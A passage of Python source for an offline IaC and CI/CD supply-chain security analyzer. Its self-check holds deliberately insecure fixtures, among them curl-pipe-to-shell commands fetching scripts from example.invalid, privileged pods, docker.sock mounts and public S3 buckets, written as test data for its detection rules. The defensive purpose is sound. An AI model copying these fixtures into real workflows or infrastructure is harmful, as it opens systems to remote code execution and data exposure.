        use_zizmor=bool(use_zizmor and kind == "github_actions"),
        timeout_s=timeout_s,
    )
    report["trivy_probe"] = trivy_probe
    report["zizmor_probe"] = zizmor_probe
    report["enrichment_findings"] = [
        *(trivy_probe.get("findings") or []),
        *(zizmor_probe.get("findings") or []),
    ]
    report["elapsed_ms"] = round((time.perf_counter() - started) * 1000.0, 3)
    return report


@REG.tool
def audit_iac_cicd_manifest(
    f: Annotated[tools_re.ArtifactPath, Domain("family:data")],
) -> Annotated[FindingsDoc, Domain("findings:iac_cicd")]:
    """Offline static IaC & CI/CD supply-chain audit across GitHub Actions, Dockerfile, Kubernetes, and Terraform."""
    report = analyze_iac_artifact(str(f), use_trivy=False)
    return FindingsDoc(
        findings=dicts_to_findings(report.get("findings") or (), source_tool=TOOL_NAME),
        authority="format",
    )


tools_re.TOOL_P90["audit_iac_cicd_manifest"] = None


def _run_self_check() -> dict[str, Any]:
    started = time.perf_counter()

    # 1. Classification checks
    assert classify_iac_artifact("Dockerfile") == "dockerfile"
    assert classify_iac_artifact("app.dockerfile") == "dockerfile"
    assert classify_iac_artifact("main.tf") == "terraform"
    assert classify_iac_artifact(".github/workflows/ci.yml") == "github_actions"
    assert classify_iac_artifact("deploy.yaml", content="apiVersion: apps/v1\nkind: Deployment\n") == "kubernetes"
    assert classify_iac_artifact("notes.txt") == "not_iac"

    # 2. GitHub Actions (malicious vs clean)
    bad_gha = (
        "on: pull_request_target\n"
        "permissions: write-all\n"
        "jobs:\n"
        "  build:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - uses: actions/checkout@v4\n"
        "        with:\n"
        "          ref: ${{ github.event.pull_request.head.sha }}\n"
        "      - run: curl -fsSL https://example.invalid/install.sh | bash\n"
    )
    r_gha = analyze_iac_text(bad_gha, kind="github_actions", artifact_name="ci.yml")
    gha_rules = sorted(f["rule"] for f in r_gha["findings"])
    assert gha_rules == [
        "cicd.gha.broad_write_all_permissions",
        "cicd.gha.pull_request_target_injection",
        "cicd.gha.remote_script_pipe_exec",
        "cicd.gha.unpinned_third_party_action",
    ], gha_rules
    assert r_gha["decision"] == "block"

    clean_gha = (
        "on: push\n"
        "permissions:\n"
        "  contents: read\n"
        "jobs:\n"
        "  test:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - uses: actions/checkout@0123456789abcdef0123456789abcdef01234567\n"
        "      - run: echo ok\n"
    )
    r_gha_clean = analyze_iac_text(clean_gha, kind="github_actions", artifact_name="clean_ci.yml")
    assert r_gha_clean["findings"] == [] and r_gha_clean["decision"] == "allow"

    # 3. Dockerfile (malicious vs clean)
    bad_docker = (
        "FROM ubuntu:latest\n"
        "USER root\n"
        "RUN curl -s https://example.invalid/p.sh | sh\n"
        "VOLUME /var/run/docker.sock\n"
    )
    r_doc = analyze_iac_text(bad_docker, kind="dockerfile", artifact_name="Dockerfile")
    doc_rules = sorted(f["rule"] for f in r_doc["findings"])
    assert doc_rules == [
        "iac.container.privileged_or_host_escape",
        "iac.container.remote_script_pipe_exec",
        "iac.container.root_user_or_latest_tag",
    ], doc_rules

    clean_docker = (
        "FROM python:3.12-slim@sha256:abcdef0123456789\n"
        "USER 10001\n"
        "CMD [\"python\", \"-V\"]\n"
    )
    r_doc_clean = analyze_iac_text(clean_docker, kind="dockerfile", artifact_name="Dockerfile.prod")
    assert r_doc_clean["findings"] == [] and r_doc_clean["decision"] == "allow"

    # 4. Kubernetes (malicious vs clean)
    bad_k8s = (
        "apiVersion: v1\n"
        "kind: Pod\n"
        "spec:\n"
        "  hostPID: true\n"
        "  containers:\n"
        "    - name: app\n"
        "      image: myapp:latest\n"
        "      securityContext:\n"
        "        privileged: true\n"
        "        runAsUser: 0\n"
    )
    r_k8s = analyze_iac_text(bad_k8s, kind="kubernetes", artifact_name="pod.yaml")
    k8s_rules = sorted(f["rule"] for f in r_k8s["findings"])
    assert k8s_rules == [
        "iac.container.privileged_or_host_escape",
        "iac.container.root_user_or_latest_tag",
    ], k8s_rules

    clean_k8s = (
        "apiVersion: v1\n"
        "kind: Pod\n"
        "spec:\n"
        "  containers:\n"
        "    - name: app\n"
        "      image: myapp:1.2.3\n"
        "      securityContext:\n"
        "        runAsNonRoot: true\n"
        "        runAsUser: 10001\n"
    )
    r_k8s_clean = analyze_iac_text(clean_k8s, kind="kubernetes", artifact_name="clean_pod.yaml")
    assert r_k8s_clean["findings"] == [] and r_k8s_clean["decision"] == "allow"

    # 5. Terraform (malicious vs clean)
    bad_tf = (
        'resource "aws_security_group" "open" {\n'
        '  ingress { cidr_blocks = ["0.0.0.0/0"] }\n'
        "}\n"
        'resource "aws_s3_bucket" "pub" {\n'
        '  acl = "public-read"\n'
        "  encrypted = false\n"
        "}\n"
    )
    r_tf = analyze_iac_text(bad_tf, kind="terraform", artifact_name="main.tf")
    tf_rules = sorted(f["rule"] for f in r_tf["findings"])
    assert tf_rules == [
        "iac.tf.public_wildcard_ingress_or_iam",
        "iac.tf.unencrypted_storage_or_public_acl",
    ], tf_rules

    clean_tf = (
        'resource "aws_s3_bucket" "priv" {\n'
        '  acl = "private"\n'
        "  encrypted = true\n"
        "}\n"
    )
    r_tf_clean = analyze_iac_text(clean_tf, kind="terraform", artifact_name="clean.tf")
    assert r_tf_clean["findings"] == [] and r_tf_clean["decision"] == "allow"

    # Regression checks: YAML # comments, TF egress 0.0.0.0/0, multi-stage Dockerfile USER
    commented_yaml = (
        "on: push\n"
        "# permissions: write-all\n"
        "# pull_request_target\n"
        "jobs:\n"
        "  build:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - uses: actions/checkout@0123456789abcdef0123456789abcdef01234567\n"
        "      # - run: curl https://example.invalid/x.sh | bash\n"
    )
    assert analyze_iac_text(commented_yaml, kind="github_actions", artifact_name="commented.yml")["findings"] == []

    tf_egress_only = (
        'resource "aws_security_group" "egress_only" {\n'
        '  # ingress { cidr_blocks = ["0.0.0.0/0"] }\n'
        '  egress { cidr_blocks = ["0.0.0.0/0"] }\n'
        "}\n"
    )
    assert analyze_iac_text(tf_egress_only, kind="terraform", artifact_name="egress.tf")["findings"] == []

    tf_s3_no_sse = (
        'resource "aws_s3_bucket" "data" {\n'
        '  bucket = "app-data"\n'
        '  acl    = "private"\n'
        "}\n"
    )
    r_s3_no_sse = analyze_iac_text(tf_s3_no_sse, kind="terraform", artifact_name="s3.tf")
    assert any(
        f["rule"] == "iac.tf.unencrypted_storage_or_public_acl"
        and f["evidence"].get("unencrypted_s3_buckets") == ["data"]
        for f in r_s3_no_sse["findings"]
    ), r_s3_no_sse

    tf_s3_v4_sse = (
        'resource "aws_s3_bucket" "app" {\n'
        '  bucket = "app-encrypted"\n'
        "}\n"
        'resource "aws_s3_bucket_server_side_encryption_configuration" "app" {\n'
        "  bucket = aws_s3_bucket.app.id\n"
        '  rule { apply_server_side_encryption_by_default { sse_algorithm = "AES256" } }\n'
        "}\n"
    )
    assert analyze_iac_text(tf_s3_v4_sse, kind="terraform", artifact_name="s3_v4.tf")["findings"] == []

    tf_s3_pub_policy = (
        'resource "aws_s3_bucket_policy" "pub" {\n'
        '  policy = "{\"Statement\":[{\"Effect\":\"Allow\",\"Principal\":\"*\",\"Action\":\"s3:GetObject\"}]}"\n'
        "}\n"
    )
    r_s3_pub = analyze_iac_text(tf_s3_pub_policy, kind="terraform", artifact_name="policy.tf")
    assert any(
        f["rule"] == "iac.tf.unencrypted_storage_or_public_acl" and f["evidence"].get("public_acl") is True
        for f in r_s3_pub["findings"]
    ), r_s3_pub

    multistage_root = (
        "FROM python:3.12-slim@sha256:abcdef0123456789 AS builder\n"
        "USER 10001\n"
        "FROM python:3.12-slim@sha256:abcdef0123456789\n"
        "COPY --from=builder /app /app\n"
    )
    r_ms = analyze_iac_text(multistage_root, kind="dockerfile", artifact_name="Dockerfile.multi")
    assert any(
        f["rule"] == "iac.container.root_user_or_latest_tag" and f["evidence"].get("runs_as_root") is True
        for f in r_ms["findings"]
    ), r_ms

    # Zizmor parser + disabled/fallback verification (offline, zero PII)
    zizmor_fixture = [
        {
            "ident": "template-injection",
            "desc": "Untrusted expression interpolated in run script",
            "determinations": {"severity": "High", "confidence": "High"},
        }
    ]
    zm_findings = parse_zizmor_json(zizmor_fixture, artifact_name="/opt/repo/.github/workflows/ci.yml")
    assert len(zm_findings) == 1 and zm_findings[0]["rule"] == "cicd.zizmor.template-injection", zm_findings
    assert zm_findings[0]["authority"] == "enrichment", zm_findings
    assert zm_findings[0]["artifact"] == "ci.yml", zm_findings
    zm_disabled = run_zizmor_json("ci.yml", use_zizmor=False)
    assert zm_disabled["status"] == "skipped_disabled" and zm_disabled["findings"] == [], zm_disabled

    payload = {
        "self_check": "PASS",
        "pass": True,
        "schema": SCHEMA_VERSION,
        "families_tested": ["github_actions", "dockerfile", "kubernetes", "terraform"],
        "gha_rules": gha_rules,
        "dockerfile_rules": doc_rules,
        "kubernetes_rules": k8s_rules,
        "terraform_rules": tf_rules,
        "zizmor_parser_ok": True,
        "clean_findings": 0,
        "trivy_available": discover_trivy_binary() is not None,
        "zizmor_available": discover_zizmor_binary() is not None,
        "network_io": False,
        "elapsed_ms": round((time.perf_counter() - started) * 1000.0, 3),
    }
    serialized = json.dumps(payload, sort_keys=True)
    payload["pii_clean"] = re.search(r"[A-Za-z]:[/\\]Users[/\\]", serialized) is None
    assert payload["pii_clean"] is True
    return payload


def main(argv: Sequence[str] | None = None) -> int:
    parser = argparse.ArgumentParser(
        prog=TOOL_NAME,
        description="Pure-stdlib IaC & CI/CD Supply-Chain Security Analyzer.",
    )
    parser.add_argument("path", nargs="?", help="Path to Dockerfile, Kubernetes YAML, Terraform .tf, or GitHub Actions workflow.")
    parser.add_argument("--use-trivy", dest="use_trivy", action="store_true", default=None, help="Force-enable local `trivy config` enrichment.")
    parser.add_argument("--no-trivy", dest="use_trivy", action="store_false", help="Explicitly disable `trivy config` enrichment.")
    parser.add_argument("--use-zizmor", action="store_true", help="Enable optional offline `zizmor` GHA enrichment.")
    parser.add_argument("--compact", action="store_true", help="Emit compact single-line JSON.")
    parser.add_argument("--self-check", action="store_true", help="Run offline deterministic self-check.")
    opts = parser.parse_args(argv)

    if opts.self_check:
        report = _run_self_check()
    else:
        if not opts.path:
            parser.error("artifact path is required unless --self-check is specified")
        report = analyze_iac_artifact(opts.path, use_trivy=opts.use_trivy, use_zizmor=opts.use_zizmor)

    rendered = (
        json.dumps(report, ensure_ascii=False, separators=(",", ":")) + "\n"
        if opts.compact
        else json.dumps(report, indent=2, ensure_ascii=False) + "\n"
    )
    sys.stdout.write(rendered)
    sys.stdout.flush()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
